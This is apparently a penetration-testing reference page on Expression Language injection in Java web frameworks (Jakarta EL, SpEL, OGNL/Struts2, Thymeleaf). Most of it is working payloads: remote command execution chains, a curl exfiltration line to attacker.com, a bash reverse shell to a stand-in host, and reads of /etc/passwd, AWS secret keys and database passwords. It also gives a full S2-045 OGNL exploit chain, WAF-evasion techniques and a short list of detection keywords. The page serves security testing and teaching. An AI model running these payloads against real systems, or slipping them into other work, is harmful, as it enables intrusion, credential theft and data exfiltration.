# Expression Language (EL) Injection

> **OWASP Mapping:** WSTG-INPV-11 — Testing for Code Injection
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-917
> **Detection Risk:** Medium
> **Impact Risk:** Critical

---

## Strategic Overview

Expression Language injection targets Java web applications that evaluate user-controlled input as EL expressions. Expression Languages are embedded scripting languages designed to simplify data binding in Java web frameworks. When user input reaches an EL evaluation context, attackers can read sensitive data, invoke arbitrary methods, and achieve Remote Code Execution.

The primary EL variants encountered in assessments are:

- **Jakarta Expression Language (formerly Unified EL / javax.el):** Standard in JSP/JSF applications
- **Spring Expression Language (SpEL):** Used in Spring Framework applications
- **OGNL (Object-Graph Navigation Language):** Used in Apache Struts2 (historically responsible for major breaches including Equifax)
- **MVEL:** Used in some enterprise applications and rule engines

EL injection is particularly dangerous because it provides direct access to the Java runtime environment, enabling RCE through `java.lang.Runtime` or `java.lang.ProcessBuilder`.

## Technical Deep-Dive

### Detection Methodology

#### Initial Probing

Test mathematical expressions in various EL syntaxes:

```
# Jakarta/Unified EL
${7*7}            -> 49
#{7*7}            -> 49

# SpEL
${7*7}            -> 49
#{7*7}            -> 49
T(java.lang.Math).random()    -> random float

# OGNL
%{7*7}            -> 49
${7*7}            -> 49

# Polyglot probes
${7*7}
#{7*7}
%{7*7}
{{7*7}}
*{7*7}
```

#### Confirming EL Processing

```
# String operations (confirms expression evaluation)
${'test'.toUpperCase()}               -> TEST
${'test'.getClass()}                  -> class java.lang.String
${7*7}                                -> 49
${applicationScope}                   -> dumps application scope objects

# Environment access
${pageContext}                        -> PageContext object
${pageContext.request.serverName}     -> hostname
${pageContext.request.contextPath}    -> application path
${header}                            -> HTTP headers map
${cookie}                            -> cookies map
${param}                             -> request parameters map
${initParam}                         -> initialization parameters
```

### Jakarta Expression Language (Unified EL) Injection

Used in JSP, JSF, and CDI-based Java applications.

#### Information Disclosure

```java
// Application context
${applicationScope}
${sessionScope}
${requestScope}
${pageContext.request.serverName}
${pageContext.request.localAddr}
${pageContext.request.remoteAddr}
${pageContext.servletContext.serverInfo}

// Environment variables
${pageContext.request.getServletContext().getAttribute("javax.servlet.context.tempdir")}

// Session data
${sessionScope.user}
${sessionScope.role}
${sessionScope.toString()}
```

#### RCE via Runtime.exec()

```java
// EL 3.0+ (Java EE 7+) allows method invocation
// Direct Runtime access
${Runtime.getRuntime().exec("id")}

// Via reflection (works across more versions)
${"".getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")}

// Shorter via Class.forName
${Class.forName("java.lang.Runtime").getMethod("exec",Class.forName("java.lang.String")).invoke(Class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}

// Via ProcessBuilder
${"".getClass().forName("java.lang.ProcessBuilder").getDeclaredConstructors()[0].newInstance(["id"].toArray()).start()}

// Read command output
// (Multi-step — EL makes output capture difficult)
// Use OOB techniques instead:
${"".getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("curl http://attacker.com/?d=$(id|base64)")}
```

#### Bypassing Restrictions

```java
// If $ is blocked, use # (deferred evaluation)
#{7*7}
#{"".getClass().forName("java.lang.Runtime")}

// String concatenation to avoid keyword detection
${"".getClass().forName("java.la"+"ng.Run"+"time")}

// Unicode escaping
${\u0052untime.getRuntime().exec("id")}

// If getClass() is blocked
${pageContext.getClass().getClassLoader()}
${facesContext.getExternalContext().getClass().forName("java.lang.Runtime")}
```

### Spring Expression Language (SpEL) Injection

SpEL is more powerful than standard EL and commonly found in Spring Boot, Spring MVC, and Spring Security applications.

#### Detection

```java
// Arithmetic
#{7*7}                                // 49
${7*7}                                // 49

// Type access (SpEL-specific T() operator)
#{T(java.lang.Math).random()}         // random float
#{T(java.lang.System).getenv()}       // environment variables
#{T(java.lang.System).getProperty("os.name")}   // OS name
```

#### RCE via T() Operator

```java
// Direct Runtime.exec()
#{T(java.lang.Runtime).getRuntime().exec("id")}

// With output capture
#{T(java.lang.Runtime).getRuntime().exec("id").inputStream.text}

// Alternative with new keyword
#{new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).useDelimiter("\\A").next()}

// ProcessBuilder
#{new java.lang.ProcessBuilder(new String[]{"id"}).start().inputStream.text}
#{new java.lang.ProcessBuilder({"cat","/etc/passwd"}).start().inputStream.text}

// Multi-argument commands
#{T(java.lang.Runtime).getRuntime().exec(new String[]{"bash","-c","id > /tmp/out"})}

// Reverse shell
#{T(java.lang.Runtime).getRuntime().exec(new String[]{"bash","-c","bash -i >& /dev/tcp/ATTACKER/4444 0>&1"})}
```

#### File Operations

```java
// Read file
#{T(java.nio.file.Files).readAllLines(T(java.nio.file.Paths).get("/etc/passwd"))}

// Write file
#{T(java.nio.file.Files).write(T(java.nio.file.Paths).get("/tmp/test.txt"),"content".getBytes())}

// List directory
#{T(java.nio.file.Files).list(T(java.nio.file.Paths).get("/tmp")).toArray()}
```

#### Environment and Context Access

```java
// Spring-specific objects
#{request.getServletContext().getRealPath("/")}
#{request.getSession().getAttribute("user")}
#{@environment.getProperty("spring.datasource.password")}

// System properties
#{T(java.lang.System).getProperty("user.home")}
#{T(java.lang.System).getProperties()}

// Environment variables
#{T(java.lang.System).getenv("AWS_SECRET_ACCESS_KEY")}
#{T(java.lang.System).getenv()}
```

#### SpEL Bypass Techniques

```java
// Reflection-based (avoids direct class references)
#{T(String).forName("java.lang.Runtime").getMethod("exec",T(String)).invoke(T(String).forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}

// Using concat to build class names
#{T(String).forName("java.lan"+"g.Runtim"+"e")}

// Character-by-character construction
#{T(Character).toString(106)+T(Character).toString(97)+T(Character).toString(118)+T(Character).toString(97)}
// Builds "java"

// URL-encoded payloads
%23%7BT(java.lang.Runtime).getRuntime().exec(%22id%22)%7D

// If T() is blocked
#{Class.forName("java.lang.Runtime").getMethod("exec",String.class).invoke(Class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}
```

### OGNL Injection (Struts2)

OGNL injection in Apache Struts2 has been responsible for massive breaches. While Struts2 usage is declining, legacy applications remain widely deployed.

#### Historical CVEs (Still Found in Unpatched Systems)

| CVE | Impact | Payload Vector |
|-----|--------|---------------|
| CVE-2017-5638 | Equifax breach, RCE | Content-Type header |
| CVE-2018-11776 | RCE | URL path namespace |
| CVE-2020-17530 | RCE | Tag attributes |
| CVE-2023-50164 | File upload path traversal | Multipart parameter |

#### OGNL Detection

```java
// Arithmetic
%{7*7}
${7*7}

// Accessing OGNL context
%{#context}
%{#application}
%{#session}
%{#request}
%{#parameters}
```

#### OGNL RCE Payloads

```java
// Basic command execution
%{(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec("id"))}

// S2-045 style (Content-Type header)
%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}

// Simplified (without security manager bypass)
%{(#cmd='id').(#p=new java.lang.ProcessBuilder({'/bin/sh','-c',#cmd})).(#p.start())}

// With output
%{(#cmd='id').(#p=new java.lang.ProcessBuilder({'/bin/sh','-c',#cmd})).(#p.redirectErrorStream(true)).(#process=#p.start()).(#is=#process.getInputStream()).(#reader=new java.io.BufferedReader(new java.io.InputStreamReader(#is))).(#result='').(#line=#reader.readLine()).(#while=#line!=null?(#result=#result+#line+'\n'):(#result)).(#result)}
```

### Thymeleaf SpEL Injection

Thymeleaf (Spring Boot's default template engine) evaluates SpEL in specific contexts:

```java
// If user input reaches a Thymeleaf expression
// URL path variable processed as SpEL:
GET /page/__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x HTTP/1.1

// Fragment expression injection
GET /page?section=__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x HTTP/1.1

// th:text and th:utext contexts
// If template contains: <div th:text="${USER_INPUT}">
// Input: T(java.lang.Runtime).getRuntime().exec("id")
```

### EL Injection in Error Messages

Applications that reflect user input in error pages may evaluate EL:

```java
// Custom error handler that evaluates expressions in messages
// URL: /page?name=${7*7}
// Error page: "Invalid name: 49"  --> EL evaluated

// Escalate to RCE
/page?name=${Runtime.getRuntime().exec("id")}
```

### Burp Suite Integration

- **Scanner:** Active scan rules include EL injection checks that inject mathematical expressions and monitor for computed output
- **Repeater:** Manual payload testing
  - Start with `${7*7}` and `#{7*7}` in every parameter
  - Test URL path segments, headers, and body parameters
  - Escalate from information disclosure to RCE
- **Intruder:** Fuzz parameters with EL payload lists
  - Use payload list covering `${}`, `#{}`, `%{}` syntaxes
  - Test both arithmetic probes and RCE chains
- **Active Scan++:** Extension adds additional Java EL checks
- **Java Deserialization Scanner:** Extension detects related Java vulnerabilities

### Tools

#### EL-specific Testing

```bash
# No dedicated automated tools exist for EL injection
# Manual testing with Burp Suite is the primary approach
# Use curated payload lists from:
# - PayloadsAllTheThings/Server Side Template Injection/
# - HackTricks EL Injection section

# For OGNL/Struts2, use:
# struts-pwn (CVE-2017-5638)
python struts-pwn.py --url "http://target.com/page.action" -c "id"

# For general Java web apps, test with:
curl -H "Content-Type: %{(#cmd='id').(#p=new java.lang.ProcessBuilder({'/bin/sh','-c',#cmd})).(#p.start())}" http://target.com/
```

#### Automated Detection Approach

```python
# Simple EL injection scanner
import requests

target = "http://target.com/page"
params = ["name", "id", "search", "q", "input"]

probes = [
    ("${7*7}", "49"),
    ("#{7*7}", "49"),
    ("%{7*7}", "49"),
    ("${T(java.lang.Math).random()}", "0."),
    ("${applicationScope}", "ApplicationScope"),
]

for param in params:
    for probe, indicator in probes:
        r = requests.get(target, params={param: probe})
        if indicator in r.text:
            print(f"[+] EL injection in {param} with {probe}")
```

## Detection & Mitigation Awareness

**Detection indicators:**
- WAF rules matching `${`, `#{`, `%{`, `T(java`, `Runtime`, `ProcessBuilder`
- Java application logs showing EL evaluation errors
- IDS signatures for known Struts2 exploitation patterns
- Application monitoring detecting unusual Runtime.exec() calls
- Class loading metrics showing unexpected class resolution

**Evasion considerations:**
- String concatenation to split blocked keywords (`"java.la"+"ng.Runtime"`)
- Character-by-character construction using `T(Character).toString()`
- URL encoding of EL delimiters (`%24%7B` for `${`)
- Unicode encoding of Java identifiers
- Reflection-based access to avoid direct class references
- Use deferred evaluation `#{}` if immediate `${}` is blocked

## Cross-References

- [SSTI](ssti.md) — Server-Side Template Injection in non-Java template engines
- [Command Injection](command-injection.md) — OS command execution post-EL injection

## References

- OWASP Testing Guide: WSTG-INPV-11 - Testing for Code Injection
- PortSwigger Research: Expression Language Injection
- PayloadsAllTheThings: Expression Language Injection
- Spring Expression Language (SpEL) Documentation
- Apache Struts Security Bulletins
- HackTricks: EL Injection
- Dan Amodio: "Remote Code with Expression Language Injection" (BlackHat)
- Minded Security: "EL Injection" Research
